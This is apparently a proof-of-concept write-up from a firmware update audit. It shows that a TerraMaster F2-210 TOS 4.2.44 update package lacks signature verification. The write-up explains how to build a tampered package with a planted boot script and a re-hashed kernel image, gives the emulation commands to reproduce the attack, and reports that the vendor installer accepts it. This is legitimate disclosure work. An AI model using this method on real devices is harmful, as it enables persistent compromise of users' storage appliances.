# B15-02 PoC — TerraMaster F2-210, TOS 4.2.44 update package without signature verification

All vendor programs below are the unmodified files of the genuine update package
`TOS_A1.0_Update_ARM4.2_4.2.44_LTS23061206_2403260950.bz2` (sha256 `3addefe3…a13acbd`).
Only the test *input* is attacker-made. No vendor key or secret is used anywhere:
the only "signature" in the update chain is a SHA-256 value stored inside the image.

## What the PoC builds (`mk_poc.py`)

| File | Origin | Change |
|---|---|---|
| `pkg/install`, `version`, `low_version`, `kernel_version`, `check_list`, `kill_list`, `stop_service_list`, `remove_list`, `readme`, `bin/up.sh`, `lib/upgrade/platform.sh`, `sbin/sysupgrade`, `usr/www/version`, `root/.kernel` | genuine | none |
| `pkg/etc/init.d/S99b1502poc` | attacker | new boot script (`#!/bin/sh /etc/rc.common`) that writes `/tmp/b1502_pwned.txt` in `start()` |
| `pkg/etc/rc.d/S99b1502poc` → `../init.d/S99b1502poc` | attacker | boot-enable link, same form `/etc/init.d/<name> enable` creates (`etc/rc.common:54`) |
  (in the VM the ramdisk builder stores it as a regular copy of the script; `install` accepts both forms) |
| `pkg/tmp/firmware_1g.img` | genuine `tmp/firmware_1g.img` | 12 bytes `B15-02POC\0\0` written at offset 1,867,776 (kernel partition + 32 KiB), then both SHA-256 trailers recomputed |
| `img/fw_tampered.img` | same patch, trailers **not** recomputed | control: must be rejected |
| `img/fw_tampered_rehash.img` | = `pkg/tmp/firmware_1g.img` | must be accepted |

## Reproduction (run on the Tsinghua server, scratch in `report_dir/_work/`)

```sh
RD=~/FirmwareUpdateAudit/cve_reports/TerraMaster/F2-210_TOS_4.2.44_Update_Package_ARM_realtek1296__B15-02
FW=~/FirmwareUpdateAudit/downloads/batch_15/terramaster/TOS_A1.0_Update_ARM4.2_4.2.44_LTS23061206_2403260950.bz2
mkdir -p "$RD/_work" && cd "$RD/_work"
xz -dc "$FW" > sample.tar && mkdir rootfs && tar -xf sample.tar -C rootfs --no-same-owner --no-same-permissions
cp -a "$RD"/poc/emu/. .                       # mk_poc.py install_strings.py l2_setup.sh l2_run.py l1/ l2/
python3 -I mk_poc.py "$PWD/rootfs" "$PWD/poc"  # -> poc/pkg (tampered package), poc/img (patched images)

# Level 2 — vendor aarch64 binaries under qemu-aarch64 in a bubblewrap jail (about 1 minute)
bash l2_setup.sh "$PWD"                        # private copy of the rootfs as / of the jail, package in /etc/base/update
python3 -I l2_run.py "$PWD" hash               # lib/upgrade/platform.sh run by the vendor busybox
python3 -I l2_run.py "$PWD" install            # unmodified `install`; also dumps the UPX-unpacked image
python3 -I l2_run.py "$PWD" after              # planted file, boot link, staged image, planted start()
python3 -I install_strings.py l2/install_unpacked.bin

# Level 1 — full system: vendor rootfs as initramfs on a Debian arm64 kernel (about 8 minutes, one VM)
mkdir -p l1/k && tar -xJf "$RD"/emulation_evidence/arm64.tar.xz -C l1/k && (cd l1/k && sha256sum -c arm64.sha256)
python3 -I l1/mkinitramfs.py "$PWD" && python3 -I l1/run_vm.py "$PWD" 720
tr -d '\r' < l1/out/console.log                # PoC output between "=== B15-02 PoC:" and "=== B15-02 PoC end ==="
rm -rf "$RD/_work"                             # required clean-up
```

Captured outputs of the runs used in the report are in `poc/emu/logs/`
(`l1_console_poc.txt`, `l2_install.txt`, `l2_hash.txt`, `l2_after.txt`, `install_strings.txt`).

## Lab stand-ins (everything else is vendor code)

| Stand-in | Why | Effect |
|---|---|---|
| Debian 6.1.0-50-arm64 kernel + 4 virtio modules (`emulation_evidence/arm64.tar.xz`) | the vendor kernel needs the Realtek RTD1296 SoC, QEMU cannot boot it | userspace, busybox, procd and all scripts are the vendor's |
| `uname` (`l1/lab_uname`, `/lab/bin/uname` in the jail) | the installer compares `uname -r` with the package's `root/.kernel` and `uname -v` build number with `kernel_version`; the emulation kernel is not the vendor kernel | returns the vendor kernel identity strings taken from the package (`4.4.18-g8bcbd8a-dirty`, `#1235`) |
| `/proc/mtd` (`l1/lab_cat` + `l1/fake_mtd`) | `platform_check_image` refuses with fewer than 7 MTD partitions; the VM kernel has no MTD | `cat /proc/mtd` returns the 7 partition names of the board |
| `mtd` (`l1/lab_mtd`) | no NAND in the VM | records the bytes the vendor code passes to `mtd write - <label>` |
| `reboot` (`l1/lab_reboot`) | the installer reboots at the end | keeps the VM up so the result can be read |
| empty `/etc/sc.d` | created at run time by TOS on a device, not in the package; without it the installer panics (`update_tos.go:221`, nil `DirEntry` in the `WalkDir` callback) | none on the verification logic |
| busybox applet trampolines, `/bin/sh` → host dash (Level 2 only) | no binfmt_misc on the host | vendor busybox started through qemu-aarch64 |

## Result

* `platform_hash_verification` / `platform_check_image` / `platform_do_upgrade`: attacker image accepted
  (`rc=0`), the patched kernel partition is handed to `mtd write - kernel`; the same patch with a stale trailer is rejected.
* `install` (full system and jail): `[OK] update /etc/base/update/etc/init.d/S99b1502poc -> /etc/init.d/S99b1502poc`,
  `[OK] update /etc/base/update/etc/rc.d/S99b1502poc -> /etc/rc.d/S99b1502poc` (jail: `[OK] linked ../init.d/S99b1502poc -> …`),
  `[OK] update /etc/base/update/tmp/firmware_1g.img -> /tmp/firmware_1g.img`, `install complete!!!`; the planted
  `start()` writes the marker and the staged image passes the vendor pre-flash check.
